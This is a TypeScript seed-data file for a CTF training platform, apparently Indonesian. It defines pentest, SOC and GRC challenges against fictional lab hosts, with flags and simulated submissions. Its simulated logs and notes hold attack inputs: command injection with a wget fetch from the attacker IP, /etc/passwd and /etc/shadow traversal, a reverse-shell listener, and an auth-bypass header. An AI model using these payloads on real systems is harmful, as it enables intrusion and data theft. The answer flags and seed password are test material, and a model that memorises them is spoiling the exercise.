// Data simulasi CTF: 12 challenge (4 per divisi), 3 skenario, 12 peserta dengan variasi hasil submission.
// Semua target adalah host lab fiktif. Flag di sini HANYA untuk demo/uji; di backend hanya hash+salt yang disimpan.
import { uid } from '../seed'
import type { Attachment, Challenge, CtfDataset, Finding, Scenario, Submission } from './types'

const PT = uid(1, 1), MN = uid(1, 2), GR = uid(1, 3)
export const SEED_PARTICIPANT_PASSWORD = 'Peserta123!'
export const SEED_PARTICIPANT_IDS = Array.from({ length: 12 }, (_, i) => uid(3, i + 1))

const scenarios: Scenario[] = [
  { id: uid(7, 1), code: 'SC-01', name: 'Remote Code Execution (RCE)', attack_type: 'rce', difficulty: 'hard', status: 'active',
    description: 'Aplikasi web lab memiliki kelemahan yang memungkinkan eksekusi perintah tanpa otorisasi.',
    objective: 'Mengidentifikasi kerentanan dan memvalidasi dampaknya pada lingkungan simulasi yang terisolasi, lalu mendeteksi dan menilai kegagalan kontrolnya.' },
  { id: uid(7, 2), code: 'SC-02', name: 'Local File Inclusion (LFI)', attack_type: 'lfi', difficulty: 'medium', status: 'active',
    description: 'Aplikasi lab memuat file berdasarkan parameter pengguna sehingga file lokal yang seharusnya tidak dapat diakses menjadi terbaca.',
    objective: 'Menemukan artefak flag pada lab, mendeteksi jejak path traversal pada alert, dan memetakan kontrol yang gagal.' },
  { id: uid(7, 3), code: 'SC-03', name: 'Cross-Site Scripting (XSS)', attack_type: 'xss', difficulty: 'hard', status: 'active',
    description: 'Aplikasi lab menampilkan input pengguna tanpa sanitasi sehingga skrip dapat berjalan pada konteks browser korban.',
    objective: 'Membuktikan injeksi skrip pada skenario yang disiapkan, menangani insiden pencurian sesi, dan menilai risikonya.' },
]
const [S1, S2, S3] = scenarios.map((s) => s.id)

const accessLog = `203.0.113.45 - - [10/Dec/2026:08:01:12 +0000] "GET /index.php HTTP/1.1" 200 5120
10.0.0.8 - - [10/Dec/2026:08:01:40 +0000] "GET /about.php HTTP/1.1" 200 2210
203.0.113.45 - - [10/Dec/2026:08:02:03 +0000] "GET /ping.php?host=127.0.0.1 HTTP/1.1" 200 312
203.0.113.45 - - [10/Dec/2026:08:02:19 +0000] "GET /ping.php?host=127.0.0.1;id HTTP/1.1" 200 340
10.0.0.9 - - [10/Dec/2026:08:02:51 +0000] "GET /login.php HTTP/1.1" 200 1880
203.0.113.45 - - [10/Dec/2026:08:03:07 +0000] "GET /ping.php?host=127.0.0.1;cat%20/etc/passwd HTTP/1.1" 200 1744
198.51.100.7 - - [10/Dec/2026:08:03:30 +0000] "GET /index.php HTTP/1.1" 200 5120
203.0.113.45 - - [10/Dec/2026:08:04:11 +0000] "GET /ping.php?host=;wget%20http://203.0.113.45/s.sh HTTP/1.1" 200 98
10.0.0.8 - - [10/Dec/2026:08:05:02 +0000] "GET /contact.php HTTP/1.1" 200 1500`

const alerts = `time,rule,severity,src_ip,uri
08:10:01,WEB-LFI-TRAVERSAL,medium,192.0.2.88,/view.php?page=../../etc/hosts
08:10:44,WEB-SCAN-GENERIC,low,192.0.2.14,/robots.txt
08:11:09,WEB-LFI-TRAVERSAL,critical,198.51.100.23,/view.php?page=../../../../etc/shadow
08:11:30,WEB-LFI-TRAVERSAL,critical,198.51.100.23,/view.php?page=....//....//var/www/config.php
08:12:02,AUTH-BRUTE,medium,192.0.2.88,/login.php
08:12:45,WEB-SCAN-GENERIC,low,192.0.2.14,/admin/
08:13:20,WEB-LFI-TRAVERSAL,high,192.0.2.88,/view.php?page=../config`

const incidentReport = `INCIDENT REPORT IR-2026-014 (simulasi)
Ringkasan : Skrip berbahaya ditanam pada kolom komentar halaman produk.
Timeline  : 09:02 komentar berbahaya dipublikasikan; 09:10 tiga pengguna membuka halaman; 09:11 cookie sesi dikirim ke domain eksternal lab.
Cookie yang tereksfiltrasi : SESSIONID (HttpOnly tidak aktif)
Playbook IR (urutan penanganan):
  IR-C1  Invalidasi seluruh sesi aktif dan paksa login ulang
  IR-C2  Hapus komentar berbahaya dari database
  IR-C3  Terapkan output encoding dan CSP
  IR-C4  Komunikasi ke pemangku kepentingan`

const iocList = `type,value,note
domain,cdn-static.lab.example,jinak (CDN internal)
domain,update-cdn.evil.test,C2 teridentifikasi intel
sha256,9f86d081884c7d659a2feaa0c55ad015a3bf4f1b2b0b822cd15d6c15b0f00a08,hash utilitas internal
ip,10.0.0.8,workstation internal`
const dnsLog = `09:20:11 10.0.0.8 query cdn-static.lab.example
09:20:45 10.0.0.9 query update-cdn.evil.test
09:21:02 10.0.0.9 query cdn-static.lab.example
09:22:30 10.0.0.12 query mail.lab.example`

const policy = `KEBIJAKAN MANAJEMEN KERENTANAN (simulasi) v1.2
5.1 Pemindaian kerentanan dilakukan setahun sekali.
5.2 Patch sistem kritis diterapkan dalam 6 bulan sejak rilis.
5.3 Sistem lama (legacy) dikecualikan dari pemindaian.
Catatan audit: ditemukan eksploitasi RCE pada aplikasi web yang belum ditambal 5 bulan.
Referensi: ISO/IEC 27001:2022 Annex A — A.5.15 Access control, A.8.8 Management of technical vulnerabilities, A.8.15 Logging.`

const csfTable = `Pemetaan kontrol NIST CSF 2.0 (hasil audit simulasi)
ID      | Kontrol                                         | Status
GV.PO   | Kebijakan keamanan terdokumentasi               | Implemented
ID.RA   | Penilaian risiko berkala                        | Implemented
PR.AA   | Pembatasan akses file aplikasi ke web root      | NOT IMPLEMENTED
PR.DS   | Enkripsi data saat transit                      | Implemented
DE.CM   | Pemantauan log aplikasi web                     | Implemented`

const riskRegister = `ID   | Risiko                          | Likelihood(1-5) | Impact(1-5)
R-03 | Kebocoran data via LFI          | 3               | 4
R-05 | Phishing karyawan               | 4               | 3
R-07 | Pencurian sesi akibat XSS       | 4               | 5
R-09 | Kegagalan backup                | 2               | 5
Skor risiko = Likelihood x Impact.`

const incidentPolicy = `KEBIJAKAN MANAJEMEN INSIDEN v2.0 (simulasi)
4.2 Insiden harus dilaporkan ke tim IR dalam 72 jam sejak terdeteksi.
4.3 Insiden berdampak tinggi dieskalasi ke manajemen.
Persyaratan kontrol (standar organisasi): pelaporan insiden berdampak tinggi maksimal 4 jam.`


// ---- Lab WordPress + Wazuh/Suricata: lampiran untuk soal divisi Pentest & SOC (data dari hasil drill lab). ----
const reconNotes = `# Catatan recon lab -- subnet 10.10.10.0/24
netdiscover : 10.10.10.10 (Kali Linux, attacker), 10.10.10.20 (Ubuntu target: WordPress + Wazuh Agent)
Monitoring  : 10.20.20.10 (Ubuntu: Suricata + Wazuh Manager + dashboard)
nmap -sS 10.10.10.20
  22/tcp open  ssh
  80/tcp open  http
wpscan      : plugin rentan = Social Warfare, versi 3.5.2
robots.txt  : Disallow: /wp-admin/
              Allow: /wp-admin/admin-ajax.php
Directory listing terbuka : /wp-content/uploads/
Reverse shell : listener di 10.10.10.10 port 4444, user shell = www-data`

const wazuhAlerts = `waktu,sumber,rule_id,deskripsi,src_ip,dst_ip,mitre
08:43,suricata,-,Pemindaian port terdeteksi (nmap),10.10.10.10,10.10.10.20,-
09:11,suricata,100200,Serangan aplikasi web (probe SQLi),10.10.10.10,10.10.10.20,-
09:12,suricata,100200,Serangan aplikasi web (probe XSS),10.10.10.10,10.10.10.20,-
09:13,suricata,100200,Serangan aplikasi web (probe path traversal),10.10.10.10,10.10.10.20,-
09:13,suricata,100201,Serangan spesifik WordPress,10.10.10.10,10.10.10.20,-
09:40,wazuh,100103,Percobaan login WordPress,10.10.10.10,10.10.10.20,T1110
09:52,suricata,86601,HTTP Response excessive header repetition,10.10.10.20,10.10.10.10,-
10:39,wazuh,-,Reverse shell terdeteksi (koneksi keluar ke port 4444),10.10.10.20,10.10.10.10,-`

const att = (name: string, kind: Attachment['kind'], content: string): Attachment => ({ name, kind, content })

type Spec = Omit<Challenge, 'id' | 'created_at' | 'published'> & { flag: string; published?: boolean }
const specs: Spec[] = [
  { code: 'PT-RCE-01', title: 'Exploit the Vulnerable Application', team_id: PT, category: 'RCE', skill: 'Exploitation', difficulty: 'medium', points: 15,
    scenario_id: S1, target: 'http://rce.lab.local:8081', attachments: [],
    description: 'Analisis aplikasi web simulasi "NetTools" yang memiliki kerentanan tertentu. Identifikasi kerentanannya, eksploitasi pada lingkungan lab terisolasi, lalu temukan flag yang tersembunyi di server.',
    hints: ['Fitur ping menerima input host dari pengguna.', 'Pisahkan perintah tambahan dengan metakarakter shell.'], flag: 'FLAG{CYBER_DRILL_RCE_001}' },
  { code: 'PT-LFI-01', title: 'Include the Unexpected', team_id: PT, category: 'LFI', skill: 'Vulnerability Identification', difficulty: 'easy', points: 10,
    scenario_id: S2, target: 'http://192.168.56.20:8082', attachments: [],
    description: 'Halaman "viewer" memuat berkas berdasarkan parameter `page`. Temukan cara membaca berkas di luar direktori yang dimaksud dan ambil flag dari berkas artefak lab.',
    hints: ['Perhatikan parameter page pada URL.', 'Coba naik direktori dengan ../'], flag: 'FLAG{CYBER_DRILL_LFI_002}' },
  { code: 'PT-XSS-01', title: 'Script in the Comments', team_id: PT, category: 'XSS', skill: 'Validation', difficulty: 'hard', points: 20,
    scenario_id: S3, target: 'http://xss.lab.local:8083', attachments: [],
    description: 'Papan komentar lab menyaring sebagian tag. Validasi bahwa injeksi skrip tetap mungkin pada konteks browser bot lab, lalu ambil flag yang disimpan pada cookie bot.',
    hints: ['Filter hanya menghapus tag <script> huruf kecil.', 'Atribut event handler bisa dipakai.'], flag: 'FLAG{CYBER_DRILL_XSS_003}' },
  { code: 'PT-RCE-02', title: 'Write the Exploit Report', team_id: PT, category: 'RCE', skill: 'Documentation', difficulty: 'critical', points: 25,
    scenario_id: null, target: 'http://10.10.10.5:9000', attachments: [],
    description: 'Setelah berhasil mengeksploitasi layanan lab "Legacy Admin", dokumentasikan rantai eksploitasi. Kode validasi laporan ditemukan pada endpoint /report-check setelah eksploitasi penuh.',
    hints: ['Layanan ini dua tahap: autentikasi lalu eksekusi.', 'Endpoint /report-check hanya dapat diakses dari sesi root.'], flag: 'FLAG{CYBER_DRILL_RCE_REPORT_004}' },

  { code: 'SOC-LOG-01', title: 'Detect the Intrusion', team_id: MN, category: 'Log Analysis', skill: 'Log Analysis', difficulty: 'medium', points: 15,
    scenario_id: S1, target: '', attachments: [att('access.log', 'log', accessLog)],
    description: 'Dataset log akses simulasi berisi aktivitas normal dan mencurigakan. Tentukan indikator kompromi: alamat IP penyerang yang mengeksekusi perintah. Format flag: FLAG{CYBER_DRILL_SOC_<IP penyerang>}.',
    hints: ['Cari parameter host yang berisi tanda ; atau perintah shell.', 'Hanya satu IP yang mengunduh skrip dari alamat dirinya sendiri.'], flag: 'FLAG{CYBER_DRILL_SOC_203.0.113.45}' },
  { code: 'SOC-TD-01', title: 'Path Traversal Alert', team_id: MN, category: 'Threat Detection', skill: 'Threat Detection', difficulty: 'easy', points: 10,
    scenario_id: S2, target: '', attachments: [att('waf-alerts.csv', 'alert', alerts)],
    description: 'Tinjau alert monitoring WAF. Identifikasi sumber serangan LFI berseverity critical. Format flag: FLAG{CYBER_DRILL_SOC_<IP sumber>}.',
    hints: ['Filter kolom severity = critical.'], flag: 'FLAG{CYBER_DRILL_SOC_198.51.100.23}' },
  { code: 'SOC-IR-01', title: 'Contain the XSS Campaign', team_id: MN, category: 'Incident Response', skill: 'Response', difficulty: 'hard', points: 20,
    scenario_id: S3, target: '', attachments: [att('IR-2026-014.txt', 'report', incidentReport)],
    description: 'Pelajari incident report. Tentukan cookie yang bocor dan langkah containment pertama pada playbook. Format flag: FLAG{CYBER_DRILL_IR_<COOKIE>_<ID LANGKAH>}.',
    hints: ['Langkah pertama pada playbook adalah IR-C1.'], flag: 'FLAG{CYBER_DRILL_IR_SESSIONID_IR-C1}' },
  { code: 'SOC-TI-01', title: 'IOC Matching', team_id: MN, category: 'Threat Intelligence', skill: 'Incident Identification', difficulty: 'medium', points: 15,
    scenario_id: null, target: '', attachments: [att('ioc-feed.csv', 'ioc', iocList), att('dns.log', 'log', dnsLog)],
    description: 'Cocokkan feed indikator ancaman dengan log DNS. Domain berbahaya mana yang diakses host internal? Format flag: FLAG{CYBER_DRILL_TI_<domain>}.',
    hints: ['Hanya satu domain pada feed yang bertanda C2.'], flag: 'FLAG{CYBER_DRILL_TI_update-cdn.evil.test}' },

  { code: 'GRC-ISO-01', title: 'Find the Compliance Gap', team_id: GR, category: 'ISO 27001', skill: 'Compliance Analysis', difficulty: 'medium', points: 15,
    scenario_id: S1, target: '', attachments: [att('vuln-mgmt-policy.txt', 'document', policy)],
    description: 'Dokumen kebijakan dan catatan audit simulasi diberikan. Tentukan kontrol Annex A yang tidak terpenuhi pada insiden RCE. Format flag: FLAG{CYBER_DRILL_GRC_<ID KONTROL>}.',
    hints: ['Kegagalan terkait penambalan dan pemindaian kerentanan teknis.'], flag: 'FLAG{CYBER_DRILL_GRC_A.8.8}' },
  { code: 'GRC-NIST-01', title: 'Map the Control Failure', team_id: GR, category: 'NIST Framework', skill: 'Control Evaluation', difficulty: 'medium', points: 15,
    scenario_id: S2, target: '', attachments: [att('csf-mapping.txt', 'document', csfTable)],
    description: 'Dari tabel pemetaan NIST CSF 2.0, identifikasi kontrol yang tidak diterapkan dan menyebabkan LFI. Format flag: FLAG{CYBER_DRILL_GRC_<ID KONTROL>}.',
    hints: ['Cari status NOT IMPLEMENTED.'], flag: 'FLAG{CYBER_DRILL_GRC_PR.AA}' },
  { code: 'GRC-RISK-01', title: 'Rate the Risk', team_id: GR, category: 'Risk Assessment', skill: 'Risk Assessment', difficulty: 'hard', points: 20,
    scenario_id: S3, target: '', attachments: [att('risk-register.txt', 'document', riskRegister)],
    description: 'Hitung skor setiap risiko pada register, lalu laporkan risiko tertinggi. Format flag: FLAG{CYBER_DRILL_GRC_RISK_<ID>_<SKOR>}.',
    hints: ['Skor = Likelihood x Impact.'], flag: 'FLAG{CYBER_DRILL_GRC_RISK_R-07_20}' },
  { code: 'GRC-SC-01', title: 'Incident Management Policy Review', team_id: GR, category: 'Security Compliance', skill: 'Documentation', difficulty: 'easy', points: 10,
    scenario_id: null, target: '', attachments: [att('incident-policy.txt', 'document', incidentPolicy)],
    description: 'Bandingkan kebijakan dengan persyaratan kontrol organisasi. Format flag: FLAG{CYBER_DRILL_GRC_<JAM KEBIJAKAN>H_TO_<JAM PERSYARATAN>H}.',
    hints: ['Bandingkan dua angka batas waktu pelaporan.'], flag: 'FLAG{CYBER_DRILL_GRC_72H_TO_4H}' },

  // ---- Lab WordPress + Wazuh/Suricata ----
  { code: 'PT-RECON-01', title: 'Siapa Penyerangnya?', team_id: PT, category: 'Recon', skill: 'Documentation', difficulty: 'easy', points: 50,
    scenario_id: null, target: '10.10.10.10', attachments: [att('recon-notes.txt', 'document', reconNotes)],
    description: 'Mesin Kali Linux dipakai sebagai attacker pada lab. Berdasarkan hasil netdiscover, tentukan IP mesin attacker. Format flag: FLAG{CYBER_DRILL_RECON_IP_<IP, titik diganti _>}.',
    hints: ['Kali Linux berada di subnet 10.10.10.0/24.'], flag: 'FLAG{CYBER_DRILL_RECON_IP_10_10_10_10}' },
  { code: 'PT-RECON-02', title: 'Target Terkunci', team_id: PT, category: 'Recon', skill: 'Vulnerability Identification', difficulty: 'easy', points: 50,
    scenario_id: null, target: '10.10.10.20', attachments: [att('recon-notes.txt', 'document', reconNotes)],
    description: 'Tentukan IP Ubuntu target yang menjalankan WordPress. Format flag: FLAG{CYBER_DRILL_RECON_TARGET_<IP, titik diganti _>}.',
    hints: ['Target dan attacker berada di subnet yang sama.'], flag: 'FLAG{CYBER_DRILL_RECON_TARGET_10_10_10_20}' },
  { code: 'PT-RECON-03', title: 'Pintu yang Terbuka', team_id: PT, category: 'Recon', skill: 'Vulnerability Identification', difficulty: 'medium', points: 100,
    scenario_id: null, target: '10.10.10.20', attachments: [att('recon-notes.txt', 'document', reconNotes)],
    description: 'Hasil nmap -sS pada target menunjukkan dua port terbuka. Urutkan dari kecil ke besar. Format flag: FLAG{CYBER_DRILL_RECON_PORTS_<port1>_<port2>}.',
    hints: ['Satu untuk remote login, satu untuk web.'], flag: 'FLAG{CYBER_DRILL_RECON_PORTS_22_80}' },
  { code: 'PT-RECON-04', title: 'Mesin Pengawas', team_id: PT, category: 'Recon', skill: 'Documentation', difficulty: 'easy', points: 75,
    scenario_id: null, target: '10.20.20.10', attachments: [att('recon-notes.txt', 'document', reconNotes)],
    description: 'Lab memiliki mesin monitoring (Suricata + Wazuh Manager + dashboard) di segmen jaringan lain. Berapa IP-nya? Format flag: FLAG{CYBER_DRILL_RECON_MONITOR_<IP, titik diganti _>}.',
    hints: ['Segmennya 10.20.20.0/24.'], flag: 'FLAG{CYBER_DRILL_RECON_MONITOR_10_20_20_10}' },
  { code: 'PT-WP-01', title: 'Plugin Rentan', team_id: PT, category: 'WordPress', skill: 'Vulnerability Identification', difficulty: 'medium', points: 125,
    scenario_id: null, target: '10.10.10.20', attachments: [att('recon-notes.txt', 'document', reconNotes)],
    description: 'WPScan menemukan satu plugin WordPress yang rentan. Apa nama plugin-nya? Format flag: FLAG{CYBER_DRILL_WP_PLUGIN_<nama-plugin huruf kecil, spasi diganti ->}.',
    hints: ['Lihat bagian plugin pada keluaran WPScan.'], flag: 'FLAG{CYBER_DRILL_WP_PLUGIN_social-warfare}' },
  { code: 'PT-WP-02', title: 'Versi yang Rentan', team_id: PT, category: 'WordPress', skill: 'Vulnerability Identification', difficulty: 'medium', points: 150,
    scenario_id: null, target: '10.10.10.20', attachments: [att('recon-notes.txt', 'document', reconNotes)],
    description: 'Berapa versi plugin rentan tersebut? Format flag: FLAG{CYBER_DRILL_WP_VERSION_<versi, titik diganti _>}.',
    hints: ['Versi tertera pada hasil WPScan atau readme plugin.'], flag: 'FLAG{CYBER_DRILL_WP_VERSION_3_5_2}' },
  { code: 'PT-WP-03', title: 'Rahasia di robots.txt', team_id: PT, category: 'WordPress', skill: 'Validation', difficulty: 'medium', points: 125,
    scenario_id: null, target: '10.10.10.20', attachments: [att('recon-notes.txt', 'document', reconNotes)],
    description: 'Berkas robots.txt memuat dua entry menarik, keduanya di bawah /wp-admin/. Format flag: FLAG{CYBER_DRILL_WP_ROBOTS_wp-admin_<nama file entry kedua tanpa ekstensi>}.',
    hints: ['Satu Disallow, satu Allow.'], flag: 'FLAG{CYBER_DRILL_WP_ROBOTS_wp-admin_admin-ajax}' },
  { code: 'PT-WP-04', title: 'Direktori Terbuka', team_id: PT, category: 'WordPress', skill: 'Validation', difficulty: 'medium', points: 125,
    scenario_id: null, target: '10.10.10.20', attachments: [att('recon-notes.txt', 'document', reconNotes)],
    description: 'Satu direktori WordPress menampilkan daftar isinya (directory listing). Format flag: FLAG{CYBER_DRILL_WP_LISTING_<path tanpa garis miring awal/akhir, garis miring diganti _>}.',
    hints: ['Tempat file unggahan media disimpan.'], flag: 'FLAG{CYBER_DRILL_WP_LISTING_wp-content_uploads}' },
  { code: 'PT-SHELL-01', title: 'Port Balik', team_id: PT, category: 'Exploitation', skill: 'Exploitation', difficulty: 'hard', points: 200,
    scenario_id: null, target: '10.10.10.20', attachments: [att('recon-notes.txt', 'document', reconNotes)],
    description: 'Setelah plugin dieksploitasi, target membuka koneksi balik ke attacker. Port berapa yang dipakai listener? Format flag: FLAG{CYBER_DRILL_SHELL_PORT_<port>}.',
    hints: ['Cek koneksi keluar dari target ke attacker.'], flag: 'FLAG{CYBER_DRILL_SHELL_PORT_4444}' },
  { code: 'PT-SHELL-02', title: 'Siapa Saya?', team_id: PT, category: 'Exploitation', skill: 'Documentation', difficulty: 'hard', points: 300,
    scenario_id: null, target: '10.10.10.20', attachments: [att('recon-notes.txt', 'document', reconNotes)],
    description: 'Pada reverse shell yang diperoleh, perintah whoami menunjukkan akun layanan web server. Siapa user itu? Format flag: FLAG{CYBER_DRILL_SHELL_USER_<user>}.',
    hints: ['Akun bawaan Apache pada Ubuntu.'], flag: 'FLAG{CYBER_DRILL_SHELL_USER_www-data}' },
  { code: 'SOC-WZ-01', title: 'Nmap Pertama', team_id: MN, category: 'SIEM Alerts', skill: 'Threat Detection', difficulty: 'easy', points: 75,
    scenario_id: null, target: '', attachments: [att('wazuh-suricata-alerts.csv', 'alert', wazuhAlerts)],
    description: 'Kapan pemindaian nmap pertama kali terdeteksi (jam:menit)? Format flag: FLAG{CYBER_DRILL_SOC_NMAP_<HH_MM>}.',
    hints: ['Alert paling awal pada ekspor.'], flag: 'FLAG{CYBER_DRILL_SOC_NMAP_08_43}' },
  { code: 'SOC-WZ-02', title: 'Jendela Probe Web', team_id: MN, category: 'Threat Detection', skill: 'Log Analysis', difficulty: 'medium', points: 125,
    scenario_id: null, target: '', attachments: [att('wazuh-suricata-alerts.csv', 'alert', wazuhAlerts)],
    description: 'Probe SQLi, XSS, dan path traversal terekam dalam rentang waktu tertentu. Format flag: FLAG{CYBER_DRILL_SOC_PROBE_<HH_MM awal>_TO_<HH_MM akhir>}.',
    hints: ['Lihat alert rule 100200.'], flag: 'FLAG{CYBER_DRILL_SOC_PROBE_09_11_TO_09_13}' },
  { code: 'SOC-WZ-03', title: 'Reverse Shell Tercatat', team_id: MN, category: 'Threat Detection', skill: 'Incident Identification', difficulty: 'medium', points: 150,
    scenario_id: null, target: '', attachments: [att('wazuh-suricata-alerts.csv', 'alert', wazuhAlerts)],
    description: 'Pada jam berapa alert reverse shell tercatat di Wazuh? Format flag: FLAG{CYBER_DRILL_SOC_REVSHELL_<HH_MM>}.',
    hints: ['Cari koneksi keluar dari target ke port 4444.'], flag: 'FLAG{CYBER_DRILL_SOC_REVSHELL_10_39}' },
  { code: 'SOC-WZ-04', title: 'Aturan Login WordPress', team_id: MN, category: 'SIEM Alerts', skill: 'Log Analysis', difficulty: 'medium', points: 100,
    scenario_id: null, target: '', attachments: [att('wazuh-suricata-alerts.csv', 'alert', wazuhAlerts)],
    description: 'Rule ID mana yang ter-trigger oleh percobaan login WordPress? Format flag: FLAG{CYBER_DRILL_SOC_RULE_<rule id>}.',
    hints: ['Deskripsinya menyebut login WordPress.'], flag: 'FLAG{CYBER_DRILL_SOC_RULE_100103}' },
  { code: 'SOC-MITRE-01', title: 'Teknik Brute Force', team_id: MN, category: 'MITRE ATT&CK', skill: 'Incident Identification', difficulty: 'hard', points: 200,
    scenario_id: null, target: '', attachments: [att('wazuh-suricata-alerts.csv', 'alert', wazuhAlerts)],
    description: 'Rule login WordPress terpetakan ke teknik MITRE ATT&CK mana (kolom mitre)? Format flag: FLAG{CYBER_DRILL_SOC_MITRE_<ID teknik>}.',
    hints: ['Brute Force.'], flag: 'FLAG{CYBER_DRILL_SOC_MITRE_T1110}' },
  { code: 'SOC-SUR-01', title: 'Grup Serangan Web', team_id: MN, category: 'SIEM Alerts', skill: 'Threat Detection', difficulty: 'medium', points: 125,
    scenario_id: null, target: '', attachments: [att('wazuh-suricata-alerts.csv', 'alert', wazuhAlerts)],
    description: 'Rule ID Suricata mana yang menjadi grup serangan aplikasi web (SQLi/XSS/path traversal)? Format flag: FLAG{CYBER_DRILL_SOC_RULE_<rule id>}.',
    hints: ['Muncul pada jam 09:11–09:13.'], flag: 'FLAG{CYBER_DRILL_SOC_RULE_100200}' },
  { code: 'SOC-SUR-02', title: 'Grup Serangan WordPress', team_id: MN, category: 'SIEM Alerts', skill: 'Threat Detection', difficulty: 'hard', points: 200,
    scenario_id: null, target: '', attachments: [att('wazuh-suricata-alerts.csv', 'alert', wazuhAlerts)],
    description: 'Rule ID Suricata mana yang menjadi grup serangan spesifik WordPress? Format flag: FLAG{CYBER_DRILL_SOC_RULE_<rule id>}.',
    hints: ['Berbeda dari grup serangan web umum.'], flag: 'FLAG{CYBER_DRILL_SOC_RULE_100201}' },
  { code: 'SOC-SUR-03', title: 'Header Berulang', team_id: MN, category: 'Threat Intelligence', skill: 'Response', difficulty: 'hard', points: 250,
    scenario_id: null, target: '', attachments: [att('wazuh-suricata-alerts.csv', 'alert', wazuhAlerts)],
    description: 'Rule ID mana yang memberi alert "HTTP Response excessive header repetition"? Format flag: FLAG{CYBER_DRILL_SOC_RULE_<rule id>}.',
    hints: ['Cari deskripsi persis itu pada ekspor alert.'], flag: 'FLAG{CYBER_DRILL_SOC_RULE_86601}' },
]

export interface SeedSecret { challenge_id: string; salt: string; flag: string }

/** pola[participant][challenge urutan spec]: 1 = solved, x = hanya percobaan salah, 0 = belum mencoba. */
const PATTERNS = [
  '1010', '1100', '0010', '1111' + '1'.repeat(10),      // Pentest: Albryan, Arsito, Alvino, Angelica
  '0010', '1000', '1101', '1111' + '1'.repeat(8),      // SOC: Jovan, Johanes, Joshua, Jonathan
  '1100', 'x000', '1011', '1111',      // GRC: Aulia, Rahma, Husni, Elok
]

/** Contoh temuan (simulasi): satu diterima, satu menunggu, satu perlu info. Semua target host lab. */
function seedFindings(startMs: number): Finding[] {
  const at = (min: number) => new Date(startMs + min * 60_000).toISOString()
  return [
    { id: uid(9, 1), participant_id: SEED_PARTICIPANT_IDS[3], kind: 'new_vuln', title: 'Path traversal pada endpoint unduh laporan', severity: 'high',
      target: 'reports.lab.local', description: 'Parameter file pada /download tidak dinormalisasi sehingga dapat keluar dari direktori laporan (lab).',
      steps: '1. Buka /download?file=laporan.pdf\n2. Ubah menjadi ../../etc/hostname\n3. Isi file host lab dikembalikan.', impact: 'Pembacaan file sembarang pada server lab.',
      status: 'accepted', points: 25, reviewer_note: 'Terbukti, dapat direproduksi.', created_at: at(210), reviewed_at: at(250) },
    { id: uid(9, 2), participant_id: SEED_PARTICIPANT_IDS[1], kind: 'zero_day', title: 'Bypass autentikasi lewat header X-Forwarded-User', severity: 'critical',
      target: '10.10.0.12', description: 'Gateway lab mempercayai header X-Forwarded-User dari klien sehingga sesi admin dapat dipalsukan.',
      steps: '1. Kirim GET /admin dengan header X-Forwarded-User: admin\n2. Halaman admin tampil tanpa login.', impact: 'Pengambilalihan akun administratif di lab.',
      status: 'pending', points: 0, reviewer_note: '', created_at: at(400), reviewed_at: null },
    { id: uid(9, 3), participant_id: SEED_PARTICIPANT_IDS[2], kind: 'new_vuln', title: 'Reflected XSS pada parameter pencarian', severity: 'medium',
      target: 'portal.lab', description: 'Parameter q dipantulkan tanpa encoding pada halaman hasil.', steps: 'Masukkan payload uji pada parameter q.', impact: 'Eksekusi skrip pada sesi korban (lab).',
      status: 'need_info', points: 0, reviewer_note: 'Lampirkan payload dan versi komponen yang diuji.', created_at: at(300), reviewed_at: at(330) },
  ]
}

export function buildCtfSeed(nowMs: number): { data: CtfDataset; secrets: SeedSecret[] } {
  const startMs = nowMs - 8 * 3_600_000
  const challenges: Challenge[] = specs.map((s, i) => {
    const { flag: _f, published, ...rest } = s
    return { ...rest, id: uid(6, i + 1), published: published ?? true, created_at: new Date(startMs - 3_600_000).toISOString() }
  })
  const secrets: SeedSecret[] = specs.map((s, i) => ({ challenge_id: uid(6, i + 1), salt: `seed-${s.code.toLowerCase()}`, flag: s.flag }))

  const subs: Submission[] = []
  let n = 1
  const push = (c: Challenge, p: string, status: Submission['status'], at: number) =>
    subs.push({ id: uid(8, n++), challenge_id: c.id, participant_id: p, status, at: new Date(at).toISOString() })

  PATTERNS.forEach((pattern, pi) => {
    const team = pi < 4 ? PT : pi < 8 ? MN : GR
    const own = challenges.filter((c) => c.team_id === team)
    pattern.split('').forEach((ch, ci) => {
      if (ch === '0') return
      const c = own[ci]
      const pid = SEED_PARTICIPANT_IDS[pi]
      // Waktu deterministik 20–460 menit sejak drill dimulai, selalu sebelum "sekarang".
      const solveAt = startMs + (20 + ((pi * 47 + ci * 83) % 440)) * 60_000
      const wrong = ch === 'x' ? 4 : (pi + ci) % 4
      for (let w = 0; w < wrong; w++) push(c, pid, 'incorrect', solveAt - (wrong - w) * (45_000 + ((pi + w) % 3) * 20_000))
      if (ch === '1') {
        push(c, pid, 'accepted', solveAt)
        if ((pi + ci) % 5 === 0) push(c, pid, 'already_solved', solveAt + 6 * 60_000)
      }
    })
  })
  subs.sort((a, b) => a.at.localeCompare(b.at))

  return {
    data: {
      challenges, scenarios, submissions: subs, findings: seedFindings(startMs),
      state: { status: 'running', started_at: new Date(startMs).toISOString(), ended_at: null, updated_at: new Date(startMs).toISOString() },
    },
    secrets,
  }
}
